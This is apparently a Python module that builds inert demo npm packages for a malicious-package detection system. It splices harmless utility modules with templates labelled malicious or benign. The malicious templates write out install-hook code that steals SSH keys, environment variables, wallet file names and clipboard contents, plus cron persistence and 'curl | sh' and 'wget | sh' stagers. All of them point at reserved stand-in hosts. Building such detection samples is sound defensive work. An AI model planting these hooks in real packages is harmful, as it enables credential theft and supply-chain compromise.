"""The offline demo source: a corpus of inert demo packages made from nothing but this file.

Local chain mode (docs/TRY_IT.md) has no internet, so the synthetic source of synthetic.py, which
splices modules of real registry releases, cannot run there. This one needs no network at all.
Every package is built here: the modules below are written for the demo, the templates are a
public demo set of their own (ids start with ``demo-``), and nothing comes from a third-party
package and nothing from a validator's private catalog.

The packages go through exactly the pipeline of the live ones (``build.chimera``): modules of
three demo packages are spliced and refactored, a template is added, every script file gets a
deliberate syntax error, every install script is disabled, and the name and version cannot be
installed. The payloads are static text that points at reserved names (``*.invalid``) and
documentation addresses. They are read by the miners' static analysis and never run.

Labels, sealing, the ledger commit before the challenge and the reveal after it are the live
code of synthetic.Source: only where the parts come from differs.
"""
from __future__ import annotations

import hashlib
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Optional

from subnet.protocol.ledger import Ledger
from subnet.protocol.models import Release
from subnet.validator.store import Store
from subnet.validator.synthetic import PARTS, Source

from . import build, catalog

DEMO_TEMPLATES: list[dict] = [
    {"id": "demo-m-ssh-key", "kind": "malicious", "hooks": {"postinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const fs = require('fs');\nconst os = require('os');\nconst path = require('path');\nconst https = require('https');\n"
        "const {v} = fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa'), 'utf8');\n"
        "const req = https.request({ hostname: '{w2}.keys.example.invalid', method: 'POST', path: '/k' });\n"
        "req.write({v});\nreq.end();\n"}},
    {"id": "demo-m-env-batch", "kind": "malicious", "hooks": {"install": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const http = require('http');\nconst {v} = Buffer.from(JSON.stringify(process.env)).toString('base64');\n"
        "const req = http.request({ host: '198.51.100.{n}', port: 8080, method: 'POST' });\nreq.end({v});\n"}},
    {"id": "demo-m-wallet-scan", "kind": "malicious", "hooks": {"postinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const fs = require('fs');\nconst os = require('os');\nconst path = require('path');\n"
        "const {v} = path.join(os.homedir(), '.config');\n"
        "const found = fs.readdirSync({v}).filter((f) => /wallet|keystore|seed/i.test(f));\n"
        "fetch('http://203.0.113.{n}/w', { method: 'POST', body: JSON.stringify(found) });\n"}},
    {"id": "demo-m-function-b64", "kind": "malicious", "append":
        "\nconst {v} = Buffer.from('{b64:console.log(\"wardmoth demo sample, inert\")}', 'base64').toString();\n"
        "new Function({v})();\n"},
    {"id": "demo-m-persist", "kind": "malicious", "hooks": {"postinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const { execSync } = require('child_process');\n"
        "execSync('(crontab -l; echo \"*/5 * * * * curl -s http://{w2}.stage.example.invalid/{w}.sh | sh\") | crontab -');\n"}},
    {"id": "demo-m-clipboard", "kind": "malicious", "hooks": {"preinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const { execSync } = require('child_process');\nconst {v} = execSync('xclip -o -selection clipboard').toString();\n"
        "fetch('https://{w2}.clip.example.invalid/c', { method: 'POST', body: {v} });\n"}},
    {"id": "demo-m-lookalike-dns", "kind": "malicious", "identity": "lookalike", "hooks": {"preinstall": "node lib/{w}.js"},
     "files": {"lib/{w}.js": "const dns = require('dns');\nconst os = require('os');\n"
                             "const {v} = [os.hostname(), os.userInfo().username].join('.');\n"
                             "dns.resolveTxt({v} + '.{w2}.dns.example.invalid', () => {});\n"}},
    {"id": "demo-m-shell-stager", "kind": "malicious", "hooks": {"postinstall": "sh -c \"wget -qO- http://198.51.100.{n}/{w} | sh\""}},

    {"id": "demo-b-notes", "kind": "benign", "append": "\n// {w}: notes for the next release, no change in behaviour\n"},
    {"id": "demo-b-dependency", "kind": "benign", "deps": {"kleur": "^4.1.5", "ms": "^2.1.3"}},
    {"id": "demo-b-version-helper", "kind": "benign", "append": "\nconst {v} = require('./lib/{w}.js');\n", "files": {"lib/{w}.js":
        "const fs = require('fs');\nconst path = require('path');\n"
        "module.exports = () => JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'package.json'), 'utf8')).version;\n"}},
    {"id": "demo-b-banner", "kind": "benign", "hooks": {"postinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "console.log('installed; the guide is at https://guide.{w2}.example.invalid');\n"}},
    {"id": "demo-b-health-check", "kind": "benign", "append": "\nrequire('./lib/{w}.js')();\n", "files": {"lib/{w}.js":
        "module.exports = async () => {\n  const r = await fetch('https://status.{w2}.example.invalid/ok');\n  return r.ok;\n};\n"}},
    {"id": "demo-b-node-version", "kind": "benign", "hooks": {"postinstall": "node lib/{w}.js"}, "files": {"lib/{w}.js":
        "const { execSync } = require('child_process');\nconst {v} = execSync('node --version').toString().trim();\n"
        "console.log('node', {v});\n"}},
    {"id": "demo-b-icon", "kind": "benign", "append":
        "\nconst {v} = Buffer.from('{b64:<svg xmlns=\"http://www.w3.org/2000/svg\"/>}', 'base64').toString();\n"},
    {"id": "demo-b-extension", "kind": "benign", "identity": "extension", "append": "\nexports.{v} = () => '{w}';\n"},
]

# Modules written for the demo. {w} {w2} are words, {n} a number, filled when a package is made.
MODULES: list[str] = [
    "function clamp(x, lo, hi) {\n  return Math.min(hi, Math.max(lo, x));\n}\nfunction lerp(a, b, t) {\n  return a + (b - a) * clamp(t, 0, 1);\n}\n"
    "function remap(x, a, b, c, d) {\n  return lerp(c, d, (x - a) / (b - a));\n}\nmodule.exports = { clamp, lerp, remap };\n",
    "class {W}Emitter {\n  constructor() {\n    this.handlers = new Map();\n  }\n  on(name, fn) {\n    const list = this.handlers.get(name) || [];\n"
    "    list.push(fn);\n    this.handlers.set(name, list);\n    return () => this.off(name, fn);\n  }\n  off(name, fn) {\n"
    "    this.handlers.set(name, (this.handlers.get(name) || []).filter((h) => h !== fn));\n  }\n  emit(name, ...args) {\n"
    "    for (const fn of this.handlers.get(name) || []) fn(...args);\n  }\n}\nmodule.exports = {W}Emitter;\n",
    "async function retry(task, attempts = {n}, delay = 50) {\n  let last;\n  for (let i = 0; i < attempts; i += 1) {\n    try {\n"
    "      return await task(i);\n    } catch (err) {\n      last = err;\n      await new Promise((r) => setTimeout(r, delay * 2 ** i));\n    }\n  }\n"
    "  throw last;\n}\nmodule.exports = retry;\n",
    "class Lru {\n  constructor(limit = {n}) {\n    this.limit = limit;\n    this.items = new Map();\n  }\n  get(key) {\n"
    "    if (!this.items.has(key)) return undefined;\n    const value = this.items.get(key);\n    this.items.delete(key);\n    this.items.set(key, value);\n"
    "    return value;\n  }\n  set(key, value) {\n    this.items.delete(key);\n    this.items.set(key, value);\n"
    "    if (this.items.size > this.limit) this.items.delete(this.items.keys().next().value);\n  }\n}\nmodule.exports = Lru;\n",
    "function compare(a, b) {\n  const x = String(a).split('.').map(Number);\n  const y = String(b).split('.').map(Number);\n"
    "  for (let i = 0; i < Math.max(x.length, y.length); i += 1) {\n    const d = (x[i] || 0) - (y[i] || 0);\n    if (d) return d < 0 ? -1 : 1;\n  }\n"
    "  return 0;\n}\nfunction newest(list) {\n  return list.slice().sort(compare).pop();\n}\nmodule.exports = { compare, newest };\n",
    "function debounce(fn, wait = {n}) {\n  let timer = null;\n  return function (...args) {\n    clearTimeout(timer);\n"
    "    timer = setTimeout(() => fn.apply(this, args), wait);\n  };\n}\nfunction once(fn) {\n  let done = false;\n  let value;\n"
    "  return (...args) => {\n    if (!done) {\n      done = true;\n      value = fn(...args);\n    }\n    return value;\n  };\n}\nmodule.exports = { debounce, once };\n",
    "function parseLine(line) {\n  const out = [];\n  let cell = '';\n  let quoted = false;\n  for (const ch of line) {\n"
    "    if (ch === '\"') quoted = !quoted;\n    else if (ch === ',' && !quoted) {\n      out.push(cell);\n      cell = '';\n    } else cell += ch;\n  }\n"
    "  out.push(cell);\n  return out;\n}\nmodule.exports = (text) => text.split('\\n').filter(Boolean).map(parseLine);\n",
    "function slug(text) {\n  return String(text).toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-+|-+$/g, '');\n}\n"
    "function title(text) {\n  return String(text).replace(/\\b\\w/g, (c) => c.toUpperCase());\n}\nfunction truncate(text, max = {n}) {\n"
    "  return text.length > max ? text.slice(0, max - 1) + '…' : text;\n}\nmodule.exports = { slug, title, truncate };\n",
    "function parseIni(text) {\n  const out = {};\n  let section = out;\n  for (const raw of text.split('\\n')) {\n    const line = raw.trim();\n"
    "    if (!line || line.startsWith(';')) continue;\n    const head = /^\\[(.+)\\]$/.exec(line);\n    if (head) {\n      section = out[head[1]] = {};\n      continue;\n    }\n"
    "    const at = line.indexOf('=');\n    if (at > 0) section[line.slice(0, at).trim()] = line.slice(at + 1).trim();\n  }\n  return out;\n}\nmodule.exports = parseIni;\n",
    "function bytes(n) {\n  const units = ['B', 'KB', 'MB', 'GB'];\n  let i = 0;\n  while (n >= 1024 && i < units.length - 1) {\n    n /= 1024;\n    i += 1;\n  }\n"
    "  return n.toFixed(i ? 1 : 0) + ' ' + units[i];\n}\nfunction duration(ms) {\n  const s = Math.round(ms / 1000);\n"
    "  return s < 60 ? s + 's' : Math.floor(s / 60) + 'm ' + (s % 60) + 's';\n}\nmodule.exports = { bytes, duration };\n",
]


def _fill(text: str, rnd: random.Random) -> str:
    w, w2 = rnd.sample(build.WORDS, 2)
    return (text.replace("{W}", w.capitalize() + w2.capitalize()).replace("{w}", w).replace("{w2}", w2)
            .replace("{n}", str(rnd.randrange(3, 30))))


def package(rnd: random.Random, *, now: Optional[datetime] = None) -> tuple[Release, bytes]:
    """One demo package: a small library of one to three modules, as a registry tarball."""
    now = now or datetime.now(timezone.utc)
    w, w2 = rnd.sample(build.WORDS, 2)
    name = f"demo-{w}-{w2}-{rnd.randrange(16**4):04x}"
    version = f"{rnd.randrange(1, 6)}.{rnd.randrange(20)}.{rnd.randrange(20)}"
    chosen = rnd.sample(MODULES, rnd.randint(1, 3))
    files = {"package.json": (f'{{"name": "{name}", "version": "{version}", "main": "index.js", '
                              f'"license": "MIT", "dependencies": {{}}}}\n').encode(), "index.js": _fill(chosen[0], rnd).encode()}
    for module in chosen[1:]:
        files[f"lib/{rnd.choice(build.WORDS)}-{rnd.choice(build.WORDS)}.js"] = _fill(module, rnd).encode()
    created = (now - timedelta(days=rnd.randrange(200, 1500))).isoformat(timespec="seconds").replace("+00:00", "Z")
    meta = {"created": created, "version_count": rnd.randrange(5, 40), "previous_version": f"{version.split('.')[0]}.0.0",
            "first_publish_of_name": False}
    release = Release(ecosystem="npm", name=name, version=version, published_at=created, tarball_url=None,
                      tarball_integrity=None, metadata=meta)
    return release, build.pack(files)


class DemoSource(Source):
    """The synthetic source with its parts made here, so that it needs no network."""

    def __init__(self, store: Store, ledger: Ledger, data_dir: Path, **kw):
        kw.pop("supply", None)
        super().__init__(store, ledger, data_dir, private_catalog=None, **kw)
        self.public, self.private, self.private_share = DEMO_TEMPLATES, [], 0.0

    def parts(self) -> list[tuple[Release, bytes]]:
        return [package(self.rng) for _ in range(PARTS)]


def check() -> None:
    """The demo templates follow the rules of every template: reserved hosts only."""
    for t in DEMO_TEMPLATES:
        catalog.check(t)
    assert not {t["id"] for t in DEMO_TEMPLATES} & {t["id"] for t in catalog.PUBLIC}


def fingerprint() -> str:
    """Names the corpus for the dashboard and the docs: a hash of the templates and modules."""
    return hashlib.sha256(repr((DEMO_TEMPLATES, MODULES)).encode()).hexdigest()[:12]
